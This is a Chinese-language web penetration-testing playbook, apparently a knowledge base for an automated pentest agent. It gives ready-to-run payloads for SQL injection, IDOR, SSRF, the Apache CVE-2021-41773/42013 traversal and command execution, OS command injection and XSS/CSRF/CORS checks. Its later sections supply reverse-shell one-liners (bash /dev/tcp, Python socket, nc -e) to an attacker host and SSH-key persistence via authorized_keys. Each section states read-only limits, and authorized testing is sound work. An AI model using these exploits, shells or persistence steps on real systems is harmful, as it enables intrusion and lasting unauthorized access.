# Web 安全测试参考手册 (Web Inspection Playbooks)

> 整理自实战演练与 Strix 安全知识库，采用 ExpeL 规则状态机（置信度与自动淘汰机制）持续维护。

---

## SQL 注入 (SQL Injection) <a id="sqli-testing"></a>
`[ExpeL Confidence: 3 | Hits: 2]`

### 1. 攻击面与指纹
- 接口包含动态查询或拼接参数（GET `?id=`, `?category=`, POST JSON/Form）；
- 响应报错包含：`SQL syntax`, `mysql_fetch`, `pg_query`, `ORA-`, `Unclosed quotation mark`。

### 2. 探测与测试
- 报错注入：触发类型转换或语法错误获取版本信息；
- 布尔盲注：比对 `AND 1=1` 与 `AND 1=2` 的响应差异；
- 延时注入：使用 `SLEEP(5)` 或 `pg_sleep(5)` 测定响应延迟。

```bash
# 报错与类型探测原型
curl -s "http://<TARGET_HOST>:<PORT>/api/items?id=1'" -H "Accept: application/json"

# MySQL 报错提取版本原型
curl -s "http://<TARGET_HOST>:<PORT>/api/items?id=1%20AND%20extractvalue(1,concat(0x7e,version()))"
```

### 3. 验证判据
- 响应包含明确的数据库语法报错信息，或成功提取出数据库版本号。

### 4. 注意事项与限制
- 仅允许使用只读查询（`SELECT`），严禁执行 `DROP`、`UPDATE`、`DELETE` 或任何破坏性操作。

---

## 对象级越权访问 (IDOR / BOLA) <a id="idor-bola"></a>
`[ExpeL Confidence: 3 | Hits: 2]`

### 1. 攻击面与指纹
- RESTful 接口包含资源标识符（`/api/<RESOURCE>/<ID>` 或 `?user_id=<ID>`）；
- 标识符为连续数字、自增 ID 或可枚举哈希。

### 2. 探测与测试
1. 记录正常请求的报文结构；
2. 移除 `Authorization`、`Cookie` 凭据重新发包；
3. 替换为其他用户的资源 ID 发包。

```bash
# 移除认证凭据直接访问私有资源
curl -s -i "http://<TARGET_HOST>:<PORT>/api/<RESOURCE>/<ID>" -H "Accept: application/json"
```

### 3. 验证判据
- 状态码返回 `HTTP 200 OK`，且响应体包含属于其他主体的私有业务数据（如 `order_id`, `email`, `user_id`）。

### 4. 注意事项与限制
- 仅抽样 1~2 个样本证明越权存在即止，严禁大范围连续遍历。

---

## 服务端请求伪造 (SSRF) <a id="ssrf-testing"></a>
`[ExpeL Confidence: 2 | Hits: 1]`

### 1. 攻击面与指纹
- 接口接收外部 URL、图片地址或 Webhook（如 `url=`, `webhook=`, `target=`）。

### 2. 探测与测试
- 回环地址测试：`http://127.0.0.1:80`, `http://localhost`, `http://[::1]`；
- 内网元数据探测：`http://169.254.169.254/latest/meta-data/`。

```bash
# 探测回环接口
curl -s -X POST "http://<TARGET_HOST>:<PORT>/api/fetch" \
  -H "Content-Type: application/json" \
  -d '{"url": "http://127.0.0.1:80/admin"}'
```

### 3. 验证判据
- 响应包含本地管理界面回显或仅在内部监听的服务数据。

### 4. 注意事项与限制
- 证明存在后立即停止，不得用于扫描内部未授权网络。

---

## Apache 路径穿越与代码执行 (CVE-2021-41773/42013) <a id="apache-traversal"></a>
`[ExpeL Confidence: 3 | Hits: 2]`

### 1. 攻击面与指纹
- HTTP 响应头含 `Server: Apache/2.4.49` 或 `Apache/2.4.50`；
- 配置了 Alias 别名目录（如 `/icons/` 或 `/cgi-bin/`）。

### 2. 探测与测试
- Apache 2.4.49: 使用单重编码 `.%2e` 或 `%2e%2e` 绕过路径归一化；
- Apache 2.4.50: 使用双重编码 `%%32%65%%32%65` 或 `%252e%252e`。

```bash
# 文件读取探测（必须带 --path-as-is）
curl -s --path-as-is "http://<TARGET_HOST>:<PORT>/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"

# 命令执行探测 (POST cgi-bin)
curl -s --path-as-is -d "echo Content-Type: text/plain; echo; id" \
  "http://<TARGET_HOST>:<PORT>/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/bin/sh"
```

### 3. 验证判据
- 文件读取：响应匹配 `root:.*:0:0:`；
- 命令执行：响应匹配 `uid=\d+\([^)]+\)\s+gid=\d+\([^)]+\)`。

### 4. 注意事项与限制
- curl 必须显式携带 `--path-as-is`，否则客户端本地会先行规范化路径；
- 仅允许执行只读命令（如 `id`, `whoami`）。

---

## 响应头与多层编码隐写分析 <a id="header-discovery"></a>
`[ExpeL Confidence: 2 | Hits: 1]`

### 1. 攻击面与指纹
- 响应头含自定义 Cookie（如 `Set-Cookie: URI=%2Fv%2F...`）或 `X-` 调试头；
- HTML 源码中包含注释（`<!-- ... -->`）或样式隐藏（`display:none`）。

### 2. 探测与测试
```bash
# 提取响应头 Cookie 与隐蔽路径
curl -s -I "http://<TARGET_HOST>:<PORT>/" | grep -iE 'set-cookie|x-'

# 多层解码管道 (Hex -> Base64 -> Plain)
echo -n "<ENCODED_HEX>" | xxd -r -p | base64 -d
```

### 3. 验证判据
- 提取出可访问的有效子路径（如 `/v/<HASH>/`）或语义明文。

---

## 站点语义与非模板命名词根路径化 <a id="site-clues"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 攻击面与指纹
- 静态首页存在默认 `index.html` 遮蔽目录列表，常规全小写小字典未命中深层入口；
- HTML `<title>`、注释、`alt`/提示文本、非模板静态文件名（如特定语义前缀或长提示名）包含开发者/业务特征词。

### 2. 探测与测试
```bash
# 提取词根后保留原大小写、去重并同时探测目录与文件形态（严禁无依据全部强转小写）
for p in <TOKEN_ORIGINAL> <Token_Capitalized> <token_lower>; do
  for suffix in "" "/"; do
    code=$(curl -s -o /dev/null -w "%{http_code}" -m 5 "http://<TARGET_HOST>:<PORT>/${p}${suffix}")
    [ "$code" != "404" ] && echo "$code /${p}${suffix}"
  done
done
```

### 3. 验证判据
- 发现返回 `200`/`301`/`302`/`401`/`403` 的非 404 路径（若返回 `301`，需跟进 `Location` 确认指向的子目录或新页面）。

---

## 嵌套静态目录索引递归探测 <a id="recursive-index"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 攻击面与指纹
- Web 目录返回简化 `Index of` 或逐级单个子目录链接，单层目录扫描难以穿透深层嵌套路径。

### 2. 探测与测试
```bash
# 同域受限深度递归抓站，拉取后直接筛出非目录页面叶子文件
timeout 45 wget -r -np -nH -l 10 -q --timeout=5 --tries=1 -P /tmp/crawl_out "http://<TARGET_HOST>:<PORT>/<SUBDIR>/"
find /tmp/crawl_out -type f ! -name "index.html*"
```
- 若站点存在重定向或过滤规则，改用 Python 标准库 `urllib.request` 对同源 `<a href>` 做 BFS 队列遍历，直到定位非目录叶子文件。

### 3. 验证判据
- 发现深层子路径下的真实静态文件（配置、密钥哈希、备份归档等）。

---

## 异常挂起响应与大文件取证拉取 <a id="file-retrieval"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 触发情境与特征
- 从 Web 接口拉取可疑大文件（镜像、视频、加密卷、压缩包）时，普通 `curl` 全量 GET 请求挂起无响应、超时（`curl: (28)`）或空回显（`curl: (52) Empty reply`）；
- 目标服务具备反爬/流缓冲/Keep-Alive 异常或中间件长连接限制，但在 HTTP 响应头中声明了 `Accept-Ranges: bytes`。

### 2. 标准排查与下载作业流 (SOP)
1. **轻量查头与能力识别**：
   ```bash
   curl -sI -m 5 "http://<TARGET_HOST>:<PORT>/path/to/file"
   ```
   记录 `Content-Length`（文件实际字节数 $L$）与是否存在 `Accept-Ranges: bytes`。
2. **单次全量范围拉取（优先）**：
   若支持 Range，优先发送单次全量范围请求，避免无范围头时的服务端流挂起：
   ```bash
   # 单次全量拉取（0 到 L-1）
   curl -sS -m 60 -r 0-$((CONTENT_LENGTH - 1)) -o /path/to/dest "http://<TARGET_HOST>:<PORT>/path/to/file"

   # 或使用 curl 原生断点范围重试
   curl -sS -m 60 -C - -o /path/to/dest "http://<TARGET_HOST>:<PORT>/path/to/file"
   ```
3. **完整性核验与实证落盘**：
   核验实际落盘文件大小必须严格等于 `Content-Length`，计算 SHA-256 并落盘为 `[E#]`。若大小为 0 或不匹配，严禁直接开展后续逆向分析。

### 3. 作业红线与防兔子洞 (Anti-Rabbit-Hole Guardrails)
- **严禁擅自推断 1KB 极小限制**：单次小范围探测成功（如 0-1023 返回 206）不代表服务端“只允许 1KB 传输”，切勿把个别超时过度概括为“限制 1KB”；
- **严禁手搓高并发碎包脚本**：严禁编写 Node.js/Python 脚本将数 MB 文件拆分为上万个 1KB 碎片进行并发请求或基准测速；
- **必须设置明确超时**：所有下载命令必须显式指定 `-m <秒数>`（如 `-m 30` 或 `-m 60`），防止因单次阻塞耗尽任务全局生命周期。

---

## 操作系统命令注入与参数拼接测试 (OS Command Injection / RCE) <a id="command-injection"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- Web 接口或自定义 TCP 文本协议接口（如管理终端、查看文件/网络诊断端点）接收参数并在后台调用系统 Shell 执行；
- 后端缺乏严格白名单校验或参数未转义，直接拼接到 `system()`、`exec()` 或 `popen()` 中。

### 2. 标准探测作业流 (SOP)
1. **多重分隔符与拼接探针**：
   在参数后尝试经典 Shell 拼接符，测试是否触发第二条命令执行：
   ```bash
   # Web 接口探针（分号、管道符、逻辑与/或、子 Shell）
   curl -s -i "http://<TARGET_HOST>:<PORT>/endpoint?file=test;id;"
   curl -s -i "http://<TARGET_HOST>:<PORT>/endpoint?file=test|id"
   curl -s -i "http://<TARGET_HOST>:<PORT>/endpoint?file=test\$(id)"

   # 自定义网络协议 / 原始端口探针 (通过 nc 管道发送单行注入)
   printf "VIEW test.txt; id;\n" | nc -w 3 <TARGET_HOST> <PORT>
   printf "DEBUG\nVIEW notes.txt; id;\n" | nc -w 3 <TARGET_HOST> <PORT>
   ```
2. **反向 Shell 验证与非交互命令回显**：
   若无直接回显（盲注），通过带外回连或端口监听验证执行：
   ```bash
   # 测试带外连通性
   printf "VIEW test.txt; nc -e /bin/sh <ATTACKER_IP> <PORT>;\n" | nc -w 3 <TARGET_HOST> <PORT>
   ```

### 3. 验证判据 (Oracle)
- 响应报文中明确返回操作系统凭据特征：如 `uid=[0-9]+.*gid=[0-9]+`，或操作系统版本、当前用户名（`whoami`）。

### 4. 作业红线
- 严禁执行具有破坏性、覆盖性或不可逆的命令（如 `rm`、`mkfs`、系统关机重启等）；探测必须以只读命令（`id`, `whoami`, `uname -a`）为唯一验收标准。

---

## 反向 Shell 与命令通道建立 (Reverse Shell Playbook) <a id="reverse-shell"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 已通过 RCE 触发命令执行，但目标为无回显盲注（Blind RCE）或需要建立持久审计通道；
- 宿主执行环境需建立监听（`nc -lvnp <LPORT>`）。

### 2. 标准可用 Payload (避免特殊字符被截断)
```bash
# 1. 经典 Bash 交互重定向 (推荐优先尝试)
bash -i >& /dev/tcp/<ATTACKER_IP>/<LPORT> 0>&1

# 2. 避免尖括号与 URL 编码冲突的 sh -c 包装
bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/<LPORT> 0>&1'

# 3. Python3 伪终端派生 (支持交互式特权提升)
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<ATTACKER_IP>",<LPORT>));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("/bin/bash")'

# 4. 经典 Netcat (带 -e 参数支持时)
nc -e /bin/bash <ATTACKER_IP> <LPORT>
```

### 3. 验证判据 (Oracle)
- 本地监听端口接收到连接，执行 `whoami` 或 `id` 获得有效命令行回显。

---

## RCE 落地后通道巩固与低延迟交互 (Channel Consolidation) <a id="channel-consolidation"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 已通过 RCE 脚本（如网络套接字多次菜单交互、复杂的 Web 反序列化/多步注入等）取得主机单次命令执行能力；
- 每次通过原利用脚本发命令需要数秒至数十秒，后续需进行大量主机信息收集与提权排查，急需降低命令执行延迟，防止超时中断。

### 2. 标准作业流 (SOP)
1. **优先 SSH 公钥注入 (若目标 22 端口开放)**：
   测试端先准备专用密钥：
   ```bash
   [ -f ~/.ssh/id_ed25519 ] || ssh-keygen -t ed25519 -N "" -f ~/.ssh/id_ed25519
   PUBKEY=$(cat ~/.ssh/id_ed25519.pub)
   ```
   通过现有 RCE 单次执行植入命令：
   ```bash
   mkdir -p ~/.ssh && chmod 700 ~/.ssh && echo "$PUBKEY" >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys
   ```
   测试免密直连与提权基线：
   ```bash
   ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 -i ~/.ssh/id_ed25519 <USER>@<TARGET_HOST> "id"
   ```
   直连成功后，立即调用 `aegis_record_credential` 登记该 SSH 私钥与连接命令，后续所有命令执行全面切换为 `ssh` 原生直连。
2. **备选方案：极简反弹 Shell / 稳定交互中转**：
   若未开放 SSH 端口或防火墙阻断：
   - 出网正常时：在测试端使用 `nc -lvnp <PORT>` 监听，由目标触发一次性反弹 Shell；
   - 出网受限但 Web 目录可写时：写入极简单行 Webshell（仅用于受控执行，需防范公网暴露）。

### 3. 作业红线
- **严禁循环调用高延迟脚本**：严禁在后续任务中为了写小文件或排查环境，连续执行 20 至 30 次高耗时（>5s/次）的前置利用脚本；
- **后台进程管道卫生 (`setsid` 脱离)**：通过 `popen` / Web RCE 拉起端口转发器或后台守护进程时，**严禁直接写 `cmd &`**（会继承父进程 stdout 管道把原服务卡死），必须使用 `setsid <cmd> </dev/null >/tmp/bg.log 2>&1 &` 彻底断流，并在拉起后立即回验原入口是否存活；
- 写入公钥前确保操作无损（使用 `>>` 追加，严禁 `>` 覆盖）。



---

## 客户端侧验证：XSS / CSRF / CORS <a id="xss-csrf-cors"></a>

> 无浏览器环境也能做「HTTP 层可判定」的验证；本机不依赖 headless 浏览器即可给出确定性结论。

### 1. 适用场景
- 搜索框、留言、个人资料、错误页、JSONP/回调参数等把用户输入回显到 HTML；
- 存在修改资料/转账/改密等状态变更接口，需判断是否有 CSRF 防护；
- API 返回 `Access-Control-Allow-Origin`，需判断是否可跨域读取。

### 2. 标准排查作业流 (SOP)

```bash
# 反射型 XSS：用唯一标记 + 探测字符集，确认「原样回显且未编码」
P='aegis<x>"'"'"'z'
curl -s -m 8 -G "http://<HOST>:<PORT>/search" --data-urlencode "q=$P" \
  | grep -o "aegis.\{0,20\}" | head -5

# 命中特征：< 与 > 原样出现（未变成 &lt; / &gt;），且落在 HTML 文本/属性/脚本上下文
# 上下文判定：响应中标记附近是 <div>..</div>（文本）、value="..."（属性）、<script>...</script>（脚本）
```

```bash
# 存储型 XSS：提交一次，再用「无 payload 的读取请求」确认持久化回显
curl -s -m 8 -X POST "http://<HOST>:<PORT>/comment" -d "text=<b>aegis_mark</b>"
curl -s -m 8 "http://<HOST>:<PORT>/comment/list" | grep -o "aegis_mark" | head -3
# 二次请求仍返回未编码标记 = 存储型候选；随后用最小可执行 payload 复核（alert/console 标记）
```

```bash
# CSRF：先取基线请求（含 Cookie/Token），再去掉 Token / 改 Referer 重放
curl -s -i -m 8 -b /tmp/cookies.txt -X POST "http://<HOST>:<PORT>/profile/update" \
  -d "email=aegis@example.com"
# 变体：删除 CSRF token 字段、把 token 置空、改 Origin/Referer 为第三方域
curl -s -o /dev/null -w '%{http_code}\n' -m 8 -b /tmp/cookies.txt -X POST \
  "http://<HOST>:<PORT>/profile/update" -d "email=aegis2@example.com" \
  -H 'Origin: http://evil.invalid' -H 'Referer: http://evil.invalid/'
# 判定：无 token 仍 200/302 且资料实际变更 = CSRF 防护缺失
```

```bash
# CORS：反射 Origin + 允许凭据 = 可跨域读取
curl -s -i -m 8 "http://<HOST>:<PORT>/api/me" -H 'Origin: http://evil.invalid' \
  | grep -Ei 'access-control-allow-(origin|credentials)'
# 危险组合：
#   Access-Control-Allow-Origin: http://evil.invalid
#   Access-Control-Allow-Credentials: true
# 再验证 null Origin 与子域后缀绕过：Origin: null / http://evil.<DOMAIN>
```

### 3. 验证判据
- 反射型：payload 原样出现在响应中且位于可执行上下文，**并且**用最小可执行载荷（如 `<svg onload=...>`）复核仍有同样回显；
- 存储型：二次读取仍原样回显；
- CSRF：去掉 token/改 Origin 后状态变更接口仍成功，且变更可被后续查询证实；
- CORS：`ACAO` 反射任意 Origin 且 `ACAC: true`。

### 4. 注意事项与限制
- 「页面出现 payload」≠ XSS，必须确认未被 HTML 编码且上下文可执行；
- 无浏览器时不要声称「已弹窗」；结论写成「回显未编码 + 上下文可执行，具备 XSS 条件」并提供原始报文；
- CSRF 验证只能用无害字段（如邮箱标记），严禁改密码/删数据；
- CORS 只发 `GET/OPTIONS` 只读请求，禁止携带真实会话做写操作。
